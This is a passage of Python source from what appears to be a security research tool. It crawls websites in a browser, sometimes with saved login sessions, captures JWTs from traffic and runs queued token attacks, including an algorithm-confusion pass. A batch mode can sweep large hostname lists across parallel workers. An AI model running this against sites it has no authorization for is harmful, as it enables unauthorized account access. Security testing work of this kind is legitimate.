                        domain = cookie.get("domain", "")
                        if domain:
                            cookie_domains.add(domain.lstrip("."))  # Remove leading dot if present
                
                if cookie_domains:
                    logger.info(f"✓ Cookie domains: {cookie_domains}")
                    # Add the base domain AND any subdomains that have cookies
                    # Subdomains like id.atlassian.com often host auth/JWT endpoints
                    for cookie_domain in sorted(cookie_domains):
                        if cookie_domain == target_host:
                            continue
                        if not cookie_domain.endswith("." + target_host):
                            continue  # not a subdomain of our target
                        # Skip generic tracker/CDN subdomains
                        if any(cookie_domain.startswith(p) for p in [
                            "www.",  # already handled
                        ]):
                            continue
                        subdomain_url = f"https://{cookie_domain}"
                        if subdomain_url not in origins:
                            origins.append(subdomain_url)
                            logger.info(f"✓ Added subdomain origin from cookies: {subdomain_url}")
                    # Also add the bare base domain
                    base_domain_url = f"https://{target_host}"
                    if base_domain_url not in origins:
                        origins.append(base_domain_url)
                        logger.info(f"✓ Added base domain to crawl: {base_domain_url}")
            
            logger.info(f"Origins to crawl: {origins}")
            
            # Do NOT navigate here - let _crawl_and_attack_host handle all navigation and injection
            # Just verify that storage is accessible through the context
            _verify_storage_loaded(ctx, page, origins[0], logger)
            
            # Perform the crawl and attack for this host (pass storage_state for re-injection)
            _crawl_and_attack_host(ctx, page, origins, target_host, logger, storage_state=storage_state)
            ctx.close()
            
            logger.info(f"✓ Completed for host: {target_host}\n")
            
        except Exception as e:
            logger.error(f"✗ Error during manual login for {target_host}: {e}")
            logger.debug(f"Full exception: {e}", exc_info=True)
            try:
                ctx.close()
            except Exception:
                pass

        return
    from sso_monitor import SSOMonitor
    
    logger.info(f"\n{'='*60}")
    logger.info(f"Manual Login Mode - Fetching tasks from sso-monitor")
    logger.info(f"{'='*60}\n")
    
    # Initialize sso-monitor connection
    monitor = SSOMonitor(sso_server, sso_username, sso_password)
    
    # Fetch landscape task to extract domains
    try:
        landscape_doc = None
        domain = None
        try:
            get_task = {
                "task_config.task_id": task_id,
            }
            res = monitor.admin_query_db(
                collection="landscape_analysis_tres",
                method="find_one",
                query=get_task,
            )
            landscape_doc = res.get("data")
            if landscape_doc:
                domain = landscape_doc.get("domain")
                logger.info(f"✓ Found landscape task with domain: {domain}")
            else:
                logger.error(f"✗ Could not find landscape task {task_id}")
                return
        except Exception as e:
            logger.error(f"✗ Failed to fetch landscape task: {e}")
            return
        
        if not domain:
            logger.error(f"✗ No domain found in landscape task")
            return
        
        # Fetch all login trace analyses for this domain
        try:
            get_traces = {
                "domain": domain,
            }
            traces_res = monitor.admin_query_db(
                collection="login_trace_analysis_tres",
                method="find_all",
                query=get_traces,
            )
            results = traces_res.get("data", [])
            
            if not results:
                logger.warning(f"⚠ No login trace analyses found for domain {domain}")
                logger.info(f"Proceeding with manual login for hosts from landscape analysis")
                
                # Fall back to getting hosts from landscape analysis
                # For now, we'll prompt for manual navigation
                logger.warning(f"Manual login trace setup required")
                logger.info(f"Please manually navigate to the target hosts and log in")
                return
            
            logger.info(f"✓ Found {len(results)} login trace analysis result(s) for domain {domain}")
            
            # Extract unique hosts from login trace results with fallbacks
            # Dictionary to keep only the most recent trace per host
            hosts_dict = {}
            for idx, result in enumerate(results):
                try:
                    host = None
                    login_page_url = None
                    
                    # Try login_trace_analysis_result.login_page_url first
                    login_page_url = result.get("login_trace_analysis_result", {}).get("login_page_url")
                    if login_page_url:
                        parsed = urlparse(login_page_url)
                        host = parsed.netloc.replace("www.", "")
                        logger.debug(f"  - Host {idx+1}: {host} (from login_trace_analysis_result, URL: {login_page_url})")
                    
                    # Fallback to scan_config.url
                    if not host:
                        scan_url = result.get("scan_config", {}).get("url")
                        if scan_url:
                            parsed = urlparse(scan_url)
                            host = parsed.netloc.replace("www.", "")
                            login_page_url = scan_url
                            logger.debug(f"  - Host {idx+1}: {host} (from scan_config.url, URL: {scan_url})")
                    
                    # Fallback to domain
                    if not host:
                        host = domain
                        login_page_url = f"https://{domain}"
                        logger.debug(f"  - Host {idx+1}: {host} (using domain fallback, URL: {login_page_url})")
                    
                    if host and login_page_url:
                        # Keep only the most recent trace per host (highest index)
                        hosts_dict[host] = {
                            "host": host,
                            "url": login_page_url,
                            "trace_index": idx
                        }
                except Exception as e:
                    logger.warning(f"Failed to extract host from trace {idx}: {e}")
            
            # Convert dict to sorted list by trace_index to maintain order
            hosts_to_crawl = sorted(hosts_dict.values(), key=lambda x: x["trace_index"])
            
            if not hosts_to_crawl:
                logger.error(f"✗ Could not extract any hosts from login traces")
                logger.debug(f"Result sample: {results[0] if results else 'No results'}")
                return
            
            logger.info(f"Processing {len(hosts_to_crawl)} host(s) with manual login")
            
            # Process each host with manual login
            for host_idx, host_info in enumerate(hosts_to_crawl, 1):
                target_host = host_info["host"]
                target_url = host_info["url"]
                
                logger.info(f"\n{'='*60}")
                logger.info(f"Manual Login - Host {host_idx}/{len(hosts_to_crawl)}")
                logger.info(f"Host: {target_host}")
                logger.info(f"{'='*60}\n")
                
                # Initialize host configuration
                set_host(target_host)
                
                # Reinitialize logging for this domain (logs go to data/<domain>/execution.log)
                logger = setup_logging()
                
                try:
                    # Check if storage state exists for this domain
                    domain_formatted = target_host.replace(".", "_")
                    # Use relative path first, then absolute for Docker compatibility
                    storage_state_path = f"saved_state/local_storage_login_data/{domain_formatted}/state.json"
                    if not os.path.exists(storage_state_path):
                        storage_state_path = f"/app/saved_state/local_storage_login_data/{domain_formatted}/state.json"
                    storage_state = None
                    
                    if os.path.exists(storage_state_path):
                        try:
                            logger.info(f"✓ Found saved authentication state for {target_host}")
                            with open(storage_state_path, 'r') as f:
                                storage_state = json.load(f)
                            logger.info(f"✓ Loading stored login credentials")
                        except Exception as e:
                            logger.warning(f"⚠ Failed to load storage state: {e}")
                            storage_state = None
                    
                    # Create context with or without storage state
                    if storage_state:
                        logger.info(f"Creating context with saved session state...")
                        _log_storage_state_details(storage_state, logger)
                        ctx = browser.new_context(storage_state=storage_state)
                        _inject_storage_init_script(ctx, storage_state, logger)
                    else:
                        logger.warning(f"⚠ No saved login found. You will need to log in manually.")
                        logger.warning(f"   Expected path: {storage_state_path}")
                        ctx = browser.new_context()
                    
                    page = ctx.new_page()
                    page.set_default_navigation_timeout(TIMEOUT_MS)
                    
                    logger.info(f"Navigating to {target_url}...")
                    page.goto(target_url, wait_until="commit")
                    logger.info(f"✓ Page requested (not waiting for full load)")
                    
                    # Verify storage loaded if we had saved state
                    if storage_state:
                        _verify_storage_loaded(ctx, page, target_url, logger)
                    
                    logger.info(f"\n{'='*60}")
                    logger.info(f"MANUAL LOGIN REQUIRED - Host {host_idx}/{len(hosts_to_crawl)}")
                    logger.info(f"{'='*60}")
                    logger.info(f"1. A browser window has opened")
                    logger.info(f"2. Please manually log in to the website at: {target_url}")
                    logger.info(f"3. Loaded localStorage from saved session data")
                    logger.info(f"4. Starting JWT capture and attack automatically")
                    logger.info(f"{'='*60}\n")
                    
                    logger.info(f"✓ Proceeding with JWT capture and attack for {target_host}")
                    
                    # Get origins from current context
                    origins = [target_url]
                    
                    # Perform the crawl and attack for this host (pass storage_state for re-injection)
                    _crawl_and_attack_host(ctx, page, origins, target_host, logger, storage_state=storage_state)
                    ctx.close()
                    
                    logger.info(f"✓ Completed for host {host_idx}/{len(hosts_to_crawl)}: {target_host}\n")
                    
                except Exception as e:
                    logger.error(f"✗ Error during manual login for {target_host}: {e}")
                    logger.debug(f"Full exception: {e}", exc_info=True)
                    try:
                        ctx.close()
                    except Exception:
                        pass

            logger.info(f"\n{'='*60}")
            logger.info(f"✓ Completed manual login for all {len(hosts_to_crawl)} host(s)")
            logger.info(f"{'='*60}\n")
        
        except Exception as e:
            logger.error(f"✗ Failed to fetch login trace analyses: {e}")
            logger.debug(f"Full exception: {e}", exc_info=True)
            return
        
    except Exception as e:
        logger.error(f"✗ Error during manual login setup: {e}")
        logger.debug(f"Full exception: {e}", exc_info=True)


# ---------------------------------------------------------------------------
# Noauth batch-crawl helpers
# ---------------------------------------------------------------------------

_VALID_HOST_RE = re.compile(
    r'^(?:[a-zA-Z0-9](?:[a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}$'
)


def _host_underscored(host: str) -> str:
    """Return a filesystem-safe version of a hostname (dots → underscores)."""
    return host.replace(".", "_").replace(":", "_")


def _sentinel_path(host: str, kind: str) -> str:
    """Return the path for a .completed or .failed sentinel file."""
    from config import DATA_DIR
    host_dir = os.path.join(DATA_DIR, _host_underscored(host))
    return os.path.join(host_dir, f".{kind}")


def _write_sentinel(host: str, success: bool, error: Optional[str] = None) -> None:
    """Write a .completed or .failed sentinel file under data/<host_underscored>/."""
    from config import DATA_DIR
    host_dir = os.path.join(DATA_DIR, _host_underscored(host))
    os.makedirs(host_dir, exist_ok=True)
    kind = "completed" if success else "failed"
    path = os.path.join(host_dir, f".{kind}")
    ts = datetime.datetime.now(datetime.timezone.utc).isoformat()
    with open(path, "w") as f:
        f.write(f"timestamp: {ts}\n")
        if error:
            f.write(f"error: {error}\n")


def _append_progress_log(host: str, status: str, elapsed_sec: float) -> None:
    """Append one line to data/batch_progress[_wN].log."""
    from config import DATA_DIR
    worker_id = os.environ.get("WORKER_ID")
    if worker_id is not None:
        log_name = f"batch_progress_w{worker_id}.log"
    else:
        log_name = "batch_progress.log"
    log_path = os.path.join(DATA_DIR, log_name)
    ts = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    with open(log_path, "a") as f:
        f.write(f"{ts} | {status:10s} | {elapsed_sec:7.1f}s | {host}\n")


def _host_file_generator(host_file: str, resume: bool, logger,
                         worker_id: int = 0, total_workers: int = 1):
    """
    Lazily yield hostnames from a file.

    Supports two formats:
    - Plain text: one hostname per line. Skips blank lines and '#' comments.
    - CSV (detected by .csv extension): reads the first column, or the column
      named 'domain' if a header row is present. Deduplicates across rows so
      the same domain is only yielded once even if it appears multiple times.

    In both formats:
    - Validates each hostname against a basic regex; logs and skips invalids.
    - If resume=True, skips hosts whose .completed sentinel already exists.
    - If total_workers > 1, only yields hosts where global_index % total_workers == worker_id.
    """
    import csv as _csv

    skipped_resume = 0
    skipped_invalid = 0
    skipped_dup = 0
    skipped_worker = 0
    yielded = 0
    global_idx = 0

    is_csv = host_file.lower().endswith(".csv")

    def _iter_hosts_from_file(fh):
        if not is_csv:
            for raw_line in fh:
                line = raw_line.strip()
                if not line or line.startswith("#"):
                    continue
                yield line
        else:
            reader = _csv.reader(fh)
            col_index = 0  # default: first column
            header_consumed = False
            for row in reader:
                if not row:
                    continue
                if not header_consumed:
                    header_consumed = True
                    # Check if first row looks like a header (non-hostname value)
                    first = row[0].strip().lower()
                    if not _VALID_HOST_RE.match(first):
                        # First cell isn't a hostname — look for a 'domain' column by name
                        found_named = False
                        for i, col in enumerate(row):
                            if col.strip().lower() == "domain":
                                col_index = i
                                found_named = True
                                break
                        if not found_named:
                            # No 'domain' header found — auto-detect: pick the first
                            # column that contains a valid hostname (e.g. Tranco format
                            # "rank,domain" without a header row).
                            for i, col in enumerate(row):
                                if _VALID_HOST_RE.match(col.strip().lower()):
                                    col_index = i
                                    break
                            # Don't skip this row — it's data, not a header
                        else:
                            continue  # skip the actual header row
                if col_index < len(row):
                    yield row[col_index].strip()

    seen: set = set()
    with open(host_file, "r", encoding="utf-8", errors="replace") as fh:
        for raw_value in _iter_hosts_from_file(fh):
            host = raw_value.lower()

            if not _VALID_HOST_RE.match(host):
                logger.debug(f"[host-file] Skipping invalid hostname: {raw_value!r}")
                skipped_invalid += 1
                continue

            if host in seen:
                skipped_dup += 1
                continue
            seen.add(host)

            # Worker partitioning: deterministic split based on global index
            if total_workers > 1 and global_idx % total_workers != worker_id:
                global_idx += 1
                skipped_worker += 1
                continue
            global_idx += 1

            if resume and os.path.exists(_sentinel_path(host, "completed")):
                logger.debug(f"[host-file] Resuming — skipping already-completed host: {host}")
                skipped_resume += 1
                continue

            yielded += 1
            yield host

    worker_info = f", worker={worker_id}/{total_workers}, skipped_worker={skipped_worker}" if total_workers > 1 else ""
    logger.info(
        f"[host-file] Generator done — yielded={yielded}, "
        f"skipped_resume={skipped_resume}, skipped_invalid={skipped_invalid}"
        + (f", skipped_dup={skipped_dup}" if skipped_dup else "")
        + worker_info
    )


def _process_noauth_crawl(host: str, browser, logger, crawl_steps: Optional[int] = None) -> None:
    """
    Crawl a single host without authentication.

    Opens a fresh browser context, navigates to https://<host>, runs the
    standard crawl+attack pipeline, then writes a sentinel file.

    A ContextWatchdog runs in a background thread and force-closes the
    browser context after MAX_SECONDS_PER_HOST seconds, which immediately
    unblocks any stuck Playwright call.
    """
    set_host(host)
    per_host_logger = setup_logging()
    ctx = None
    watchdog = None
    t0 = time.monotonic()
    try:
        ctx = browser.new_context(
            ignore_https_errors=True,
            user_agent="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        )
        watchdog = ContextWatchdog(ctx, seconds=MAX_SECONDS_PER_HOST, host=host, browser=browser, logger=per_host_logger)
        watchdog.__enter__()

        page = ctx.new_page()
        try:
            page.goto(f"https://{host}", wait_until="domcontentloaded", timeout=15000)
        except Exception as https_err:
            # Fallback to HTTP for hosts that don't serve HTTPS
            try:
                page.goto(f"http://{host}", wait_until="domcontentloaded", timeout=15000)
            except Exception as http_err:
                err_msg = f"HTTPS: {https_err} | HTTP: {http_err}"
                per_host_logger.warning(f"[noauth] Navigation failed for {host}: {err_msg}")
                _write_sentinel(host, success=False, error=err_msg)
                _append_progress_log(host, "failed", time.monotonic() - t0)
                return

        landed_origin = page.url
        _crawl_and_attack_host(
            ctx, page, [landed_origin], host, per_host_logger,
            crawl_steps=crawl_steps,
        )
        _write_sentinel(host, success=True)
        _append_progress_log(host, "completed", time.monotonic() - t0)
    except Exception as exc:
        err_msg = str(exc)
        # Distinguish watchdog-triggered closes from other errors
        if watchdog and watchdog.timed_out:
            per_host_logger.error(f"[noauth] TIMEOUT for {host} after {MAX_SECONDS_PER_HOST}s (watchdog)")
            _write_sentinel(host, success=False, error=f"Watchdog timeout after {MAX_SECONDS_PER_HOST}s")
            _append_progress_log(host, "timeout", time.monotonic() - t0)
            raise HostCrawlTimeoutError(f"Host crawl for {host} exceeded {MAX_SECONDS_PER_HOST}s timeout")
        else:
            per_host_logger.error(f"[noauth] Error processing {host}: {err_msg}")
            _write_sentinel(host, success=False, error=err_msg)
            _append_progress_log(host, "error", time.monotonic() - t0)
    finally:
        if watchdog is not None:
            watchdog.__exit__(None, None, None)
        if ctx is not None:
            try:
                ctx.close()
            except Exception:
                pass


def _crawl_and_attack_host(
    ctx,
    page,
    origins: list,
    target_host: str,
    logger,
    storage_state: Optional[Any] = None,
    crawl_steps: Optional[int] = None,
) -> None:
    """
    Perform crawling and JWT attack for a specific host.

    Args:
        ctx: Browser context
        page: Browser page
        origins: List of origins to crawl
        target_host: Target host identifier
        logger: Logger instance
        storage_state: Optional StorageState dict to re-inject after each page navigation
        crawl_steps: Override CRAWL_STEPS for this call (None = use module-level default)
    """
    _effective_crawl_steps = crawl_steps if crawl_steps is not None else CRAWL_STEPS
    
    # Create per-host attack runner
    host_attack_runner = AttackRunner()
    
    # Reset tracking for this host
    host_seen_tokens: Set[Tuple[str, str]] = set()
    host_jwt_count: Dict[str, int] = defaultdict(int)
    captured_jwts_for_attack: List[Dict[str, Any]] = []  # Queue for deferred attacks

    # Response JWT tracking (analysis only, no attacks)
    host_seen_resp_tokens: Set[Tuple[str, str]] = set()
    host_resp_jwt_count: Dict[str, int] = defaultdict(int)
    captured_resp_jwts: List[Dict[str, Any]] = []
    
    def on_request(req) -> None:
        """Request hook for JWT detection (deferred attack execution)."""
        nonlocal host_seen_tokens, host_jwt_count, captured_jwts_for_attack
        try:
            if page.is_closed():
                return
            url = req.url
            parsed = urlparse(url)

            if parsed.scheme not in ("http", "https"):
                return

            if not is_allowed_host(parsed.netloc):
                return

            raw_headers: Dict[str, str] = dict(req.headers or {})
            headers: Dict[str, str] = {k: v for k, v in raw_headers.items()}
            
            # DEBUG: Log authentication headers to verify session cookie is being sent
            auth_headers = ['cookie', 'authorization', 'x-api-token', 'x-auth-token']
            has_auth = any(h in headers for h in auth_headers)
            if has_auth:
                for h in auth_headers:
                    if h in headers:
                        preview = headers[h][:80] if len(headers[h]) > 80 else headers[h]
                        logger.debug(f"  {h}: {preview}...")
            
            # DEBUG: Log if we're searching cookies
            if 'cookie' in headers or 'Cookie' in headers:
                logger.debug(f"  [JWT DETECTION] Searching for JWTs in Cookie header and parsed cookies")

            try:
                body = req.post_data or ""
            except Exception:
                body = ""

            jwt_hits = find_jwts_in_request(url, headers, body)

            # Validate result is a list
            if not isinstance(jwt_hits, (list, tuple)):
                logger.warning(f"Unexpected type from find_jwts_in_request: {type(jwt_hits)}")
                jwt_hits = []

            for hit in jwt_hits:
                if not isinstance(hit, dict) or "token" not in hit:
                    logger.warning(f"Invalid hit from find_jwts_in_request: {hit}")
                    continue

                tok = hit["token"]
                if not isinstance(tok, str) or not tok:
                    continue

                token_key = (tok, parsed.path)
                if token_key in host_seen_tokens:
                    continue

                if host_jwt_count[parsed.path] >= MAX_JWTS_PER_PATH:
                    logger.info(f"Path {parsed.path} already has {MAX_JWTS_PER_PATH} different JWTs processed, skipping")
                    continue

                host_seen_tokens.add(token_key)
                host_jwt_count[parsed.path] += 1

                decoded_payload = decode_jwt_payload(tok)

                cap: Dict[str, Any] = {
                    "jwt": tok,
                    "jwt_payload_decoded": decoded_payload,
                    "jwt_location": {
                        "location": hit["location"],
                        "name": hit.get("name"),
                    },
                    "url": url,
                    "path": parsed.path,
                    "method": req.method,
                    "headers": headers,
                    "body": body,
                }
                logger.info(f"✓ Found NEW JWT ({hit['location']}:{hit.get('name', '?')}) in request to {req.method} {url}")
                logger.debug(f"  JWT payload: {decoded_payload}")
                # Queue JWT for attack AFTER crawling completes (not inside async hook)
                captured_jwts_for_attack.append(cap)
        except Exception as e:
            logger.error(f"Error in on_request handler: {e}")

    page.on("request", on_request)
    
    # Auth error tracking - defined ONCE outside origins loop
    auth_invalid_count = [0]
    
    def on_response(response):
        """Monitor for 401/403 responses and detect JWTs in responses (analysis only)."""
        nonlocal host_seen_resp_tokens, host_resp_jwt_count, captured_resp_jwts
        try:
            status = response.status
            if status in [401, 403]:
                url = response.url
                logger.warning(f"⚠ Authentication error ({status}) on {url}")
                auth_invalid_count[0] += 1

                # If we get multiple auth errors, try re-injecting storage
                if auth_invalid_count[0] >= 2 and storage_state:
                    logger.warning(f"⚠ Multiple auth errors detected, re-injecting storage...")
                    try:
                        _reinject_storage_after_page_load(page, storage_state, logger)
                        auth_invalid_count[0] = 0  # Reset counter after re-injection
                    except Exception as e:
                        logger.warning(f"⚠ Failed to re-inject storage: {e}")
                        import traceback
                        logger.debug(f"  Traceback: {traceback.format_exc()}")

            # --- JWT detection in responses (analysis only, no attacks) ---
            if page.is_closed():
                return

            url = response.url
            parsed = urlparse(url)

            if parsed.scheme not in ("http", "https"):
                return
            if not is_allowed_host(parsed.netloc):
                return

            resp_headers: Dict[str, str] = dict(response.headers or {})

            # Try to read response body; may fail for redirects, binary, or disposed responses
            resp_body = ""
            try:
                # Skip large responses (> 1MB) to avoid performance issues
                content_length = resp_headers.get("content-length", "")
                if content_length and int(content_length) > 1_000_000:
                    resp_body = ""
                else:
                    resp_body = response.text()
            except Exception:
                resp_body = ""

            jwt_hits = find_jwts_in_response(resp_headers, resp_body)

            for hit in jwt_hits:
                if not isinstance(hit, dict) or "token" not in hit:
                    continue

                tok = hit["token"]
                if not isinstance(tok, str) or not tok:
                    continue

                token_key = (tok, parsed.path)
                if token_key in host_seen_resp_tokens:
                    continue

                if host_resp_jwt_count[parsed.path] >= MAX_JWTS_PER_PATH:
                    continue

                host_seen_resp_tokens.add(token_key)
                host_resp_jwt_count[parsed.path] += 1

                decoded_payload = decode_jwt_payload(tok)

                cap: Dict[str, Any] = {
                    "jwt": tok,
                    "jwt_payload_decoded": decoded_payload,
                    "jwt_location": {
                        "location": hit["location"],
                        "name": hit.get("name"),
                    },
                    "url": url,
                    "path": parsed.path,
                    "method": response.request.method,
                    "headers": resp_headers,
                    "body": None,  # don't store large response bodies
                    "response_status": status,
                }
                logger.info(f"✓ Found JWT in RESPONSE ({hit['location']}:{hit.get('name', '?')}) from {response.request.method} {url}")
                captured_resp_jwts.append(cap)
        except Exception as e:
            logger.error(f"Error in on_response handler: {e}")
    
    page.on("response", on_response)
    
    # Crawl all origins
    crawled_final_urls = set()  # Track where we actually ended up after redirects
    for idx, target_url in enumerate(origins, 1):
        logger.info(f"\n{'─'*60}")
        logger.info(f"Crawling origin {idx}/{len(origins)}: {target_url}")
        logger.info(f"{'─'*60}")
        
        if not is_allowed_host(urlparse(target_url).netloc):
            logger.warning(f"✗ Skipping origin (not allowed host): {target_url}")
            continue
        
        try:
            try:
                page.goto(target_url, wait_until="commit")
            except Exception as nav_err:
                nav_err_msg = str(nav_err).lower()
                if "interrupted by another navigation" in nav_err_msg:
                    # Previous redirect is still settling — wait for it
                    logger.debug(f"Origin navigation interrupted, waiting for settle...")
                    try:
                        page.wait_for_load_state("load", timeout=8000)
                    except Exception:
                        try:
                            page.wait_for_load_state("domcontentloaded", timeout=5000)
                        except Exception:
                            pass
                else:
                    raise  # re-raise non-redirect errors
            logger.info(f"✓ Requested {target_url} (not waiting for full load)")
            
            # Check if we were redirected to an origin we already crawled
            actual_url = page.url
            actual_origin = urlparse(actual_url).scheme + "://" + urlparse(actual_url).netloc
            if actual_origin in crawled_final_urls:
                logger.info(f"✓ Redirected to already-crawled origin {actual_origin} - skipping")
                continue
            crawled_final_urls.add(actual_origin)
            # Also mark the requested origin so we don't re-crawl it
            requested_origin = urlparse(target_url).scheme + "://" + urlparse(target_url).netloc
            crawled_final_urls.add(requested_origin)
            
            # Wait briefly for DOM to be ready (but don't hang if it never fires)
            try:
                page.wait_for_load_state("domcontentloaded", timeout=8000)
                logger.info(f"✓ DOM content loaded")
            except Exception:
                logger.info(f"✓ DOM load timeout (8s) - proceeding anyway")
            
            # Re-inject storage if available (page init may overwrite values)
            if storage_state:
                _reinject_storage_after_page_load(page, storage_state, logger)
                
                logger.info(f"✓ Storage injected, starting crawl")
            
            
            # Reset auth error counter for this origin
            auth_invalid_count[0] = 0
            
            # Verify cookies are present after navigation
            current_cookies = ctx.cookies()
            logger.info(f"Cookies in context: {len(current_cookies)}")
            if current_cookies:
                for cookie in current_cookies[:3]:  # Log first 3 cookies
                    logger.debug(f"  - {cookie.get('name')}: {cookie.get('value', '')[:50]}")
            
            # Run crawl for this origin
            logger.info(f"Starting smart crawl for {target_url}")
            smart_crawl(page, max_steps=_effective_crawl_steps)
            logger.info(f"✓ Crawl completed for {target_url}")
            
        except TimeoutError as e:
            logger.error(f"✗ Navigation timeout for {target_url}: {e}")
            logger.info("Continuing to next origin...")
            continue
        except Exception as e:
            logger.error(f"✗ Error crawling {target_url}: {type(e).__name__}: {e}")
            logger.debug(f"Full exception: {e}", exc_info=True)
            logger.info("Continuing to next origin...")
            continue
    
    logger.info(f"\n{'='*60}")
    logger.info(f"Crawl finished for {target_host}")
    logger.info(f"Executing {len(captured_jwts_for_attack)} queued JWT attacks...")
    logger.info(f"{'='*60}")
    
    # Execute all queued attacks NOW that crawling is complete
    # This avoids async/sync context issues from executing inside on_request hook
    for cap in captured_jwts_for_attack:
        try:
            host_attack_runner.register_and_attack(page, cap)
        except Exception as e:
            logger.error(f"Failed to execute attack for JWT: {e}")
    
    # Wait for all pending attacks to complete before closing context
    # This ensures the browser stays alive until all JWT variants are tested
    # Higher timeout (300s) since multiple tokens with multiple variants can take time
    if not host_attack_runner.wait_for_pending_attacks(timeout_ms=300000):
        logger.warning(f"Timeout waiting for attacks on {target_host} - some attacks may not have completed")

    # Second pass: algorithm confusion attack (needs all tokens collected first)
    if host_attack_runner.captures:
        logger.info(f"Running key confusion (algorithm confusion) second pass for {target_host}...")
        try:
            host_attack_runner.run_key_confusion_pass(page.context, target_host)
        except Exception as e:
            logger.error(f"Key confusion pass failed for {target_host}: {e}")

    page.wait_for_timeout(1000)

    # Save results per host
    if host_attack_runner.captures:
        host_attack_runner.save_to_disk()
        logger.info(f"Results saved for {target_host}")
    else:
        logger.warning(f"No JWTs found in requests for {target_host}")

    # Save response JWTs (analysis only, no attacks)
    if captured_resp_jwts:
        host_files = get_host_data_files()
        resp_file = host_files["found_resp"]
        with open(resp_file, "w", encoding="utf-8") as f:
            json.dump(captured_resp_jwts, f, indent=2)
        logger.info(f"Saved {len(captured_resp_jwts)} JWT-bearing responses to {resp_file}")
    else:
        logger.info(f"No JWTs found in responses for {target_host}")


def main() -> None:
    global CRAWL_STEPS  # may be overridden by --crawl-steps
    # Setup logging
    logger = setup_logging()
    logger.info("Starting JWT crawler and attack runner")
    
    # Parse command line arguments
    parser = argparse.ArgumentParser(
        description="JWT crawler with automated SSO login support via landscape analysis task_id"
    )
    parser.add_argument(
        "--task-id",
        help="Single landscape analysis task ID from sso-monitor"
    )
    parser.add_argument(
        "--last-n-tasks",
        type=int,
        help="Process the last N landscape analysis tasks from sso-monitor"
    )
    parser.add_argument(
        "--sso-server",
        default="127.0.0.1:8080",
        help="sso-monitor server address (default: 127.0.0.1:8080)"
    )
    parser.add_argument(
        "--sso-username",
        default="admin",
        help="sso-monitor admin username"
    )
    parser.add_argument(
        "--sso-password",
        default="changeme",
        help="sso-monitor admin password"
    )
    parser.add_argument(
        "--idp-username",
        help="IDP username for automated login (e.g., Google email)"
    )
    parser.add_argument(
        "--idp-password",
        help="IDP password for automated login"
    )
    parser.add_argument(
        "--headless",
        action="store_true",
        default=True,
        help="Run browser in headless mode (default: True)"
    )
    parser.add_argument(
        "--no-headless",
        dest="headless",
        action="store_false",
        help="Disable headless mode (show browser UI)"
    )
    parser.add_argument(
        "--run-login-trace",
        dest="rerun_login_trace",
        action="store_true",
        default=True,
        help="Re-run login trace analysis (default: True)"
    )
    parser.add_argument(
        "--no-run-login-trace",
        dest="rerun_login_trace",
        action="store_false",
        help="Do not re-run login trace analysis, use existing traces only"
    )
    parser.add_argument(
        "--login-mode",
        choices=["automatic", "manual", "noauth"],
        default="automatic",
        help=(
            "Login mode: 'automatic' (sso-monitor + auto login), "
            "'manual' (interactive browser login via sso-monitor), "
            "'noauth' (unauthenticated crawl — used automatically with --host-file) "
            "(default: automatic)"
        ),
    )
    parser.add_argument(
        "--host",
        help="Direct host URL for manual/noauth login mode (e.g., https://docker.com or docker.com). Bypasses sso-monitor lookup."
    )
    parser.add_argument(
        "--host-file",
        metavar="PATH",
        help="Path to a file with one hostname per line for unauthenticated batch crawling. Implies --login-mode noauth.",
    )
    parser.add_argument(
        "--crawl-steps",
        type=int,
        default=None,
        metavar="N",
        help=f"Override CRAWL_STEPS for this run (default: use config value, currently {CRAWL_STEPS})",
    )
    parser.add_argument(
        "--browser-recycle-interval",
        type=int,
        default=50,
        metavar="N",
        help="Relaunch the browser every N hosts in noauth batch mode to limit memory growth (default: 50)",
    )
    parser.add_argument(
        "--resume",
        action="store_true",
        default=True,
        help="Skip already-completed hosts when using --host-file (default: enabled)",
    )
    parser.add_argument(
        "--no-resume",
        dest="resume",
        action="store_false",
        help="Reprocess all hosts even if .completed sentinels exist",
    )
    parser.add_argument(
        "--worker-id",
        type=int,
        default=0,
        metavar="N",
        help="Worker index (0-based) for parallel execution. Each worker processes hosts where index %% total_workers == worker_id. (default: 0)",
    )
    parser.add_argument(
        "--total-workers",
        type=int,
        default=1,
        metavar="M",
        help="Total number of parallel workers. (default: 1, meaning process all hosts)",
    )

    args = parser.parse_args()

    # Validate worker arguments
    if args.worker_id < 0 or args.worker_id >= args.total_workers:
        parser.error(f"--worker-id must be in range [0, {args.total_workers - 1}]")
    
    # If --host-file is given and --login-mode was not explicitly set, default to noauth
    if args.host_file and args.login_mode == "automatic":
        args.login_mode = "noauth"

    # Apply --crawl-steps override at module level so all callers pick it up
    if args.crawl_steps is not None:
        CRAWL_STEPS = args.crawl_steps
        logger.info(f"CRAWL_STEPS overridden to {CRAWL_STEPS}")

    # Validation
    if args.login_mode == "noauth":
        if not args.host_file and not args.host:
            logger.error("--login-mode noauth requires either --host-file or --host")
            parser.print_help()
            return
        logger.info(
            f"Noauth mode — "
            + (f"host-file: {args.host_file}" if args.host_file else f"host: {args.host}")
        )
    elif args.login_mode.lower() == "manual" and args.host:
        logger.info(f"Manual login mode with direct host enabled")
    elif not args.task_id and not args.last_n_tasks:
        logger.error("Either --task-id, --last-n-tasks, or --host (for manual mode) is required")
        parser.print_help()
        return

    if args.login_mode.lower() == "manual":
        if args.host:
            logger.info(f"Manual login mode with direct host: {args.host}")
        else:
            logger.info(f"Manual login mode enabled - target URLs will be retrieved from sso-monitor")
    elif args.login_mode == "automatic":
        logger.info(f"Automatic login mode (via sso-monitor) enabled")

    logger.info(f"Headless mode: {args.headless}")
    logger.info(f"rerun_login_trace: {args.rerun_login_trace}")
    
    with sync_playwright() as pw:
        # NOTE: Browser is created fresh per task to avoid greenlet context pollution
        # Do NOT create a persistent browser object - reusing causes "Cannot switch to different thread" errors
        
        # Determine which task IDs to process
        cursor = None
        is_direct_host = False  # Flag for direct host mode
        
        if args.login_mode == "noauth" and args.host_file:
            # Unauthenticated batch mode — file of hostnames
            is_direct_host = True
            cursor = _host_file_generator(args.host_file, args.resume, logger,
                                         worker_id=args.worker_id,
                                         total_workers=args.total_workers)
            logger.info(f"Processing host-file in noauth mode: {args.host_file}"
                        + (f" (worker {args.worker_id}/{args.total_workers})" if args.total_workers > 1 else ""))
        elif args.login_mode == "noauth" and args.host:
            # Unauthenticated single-host mode
            is_direct_host = True
            cursor = iter([args.host])
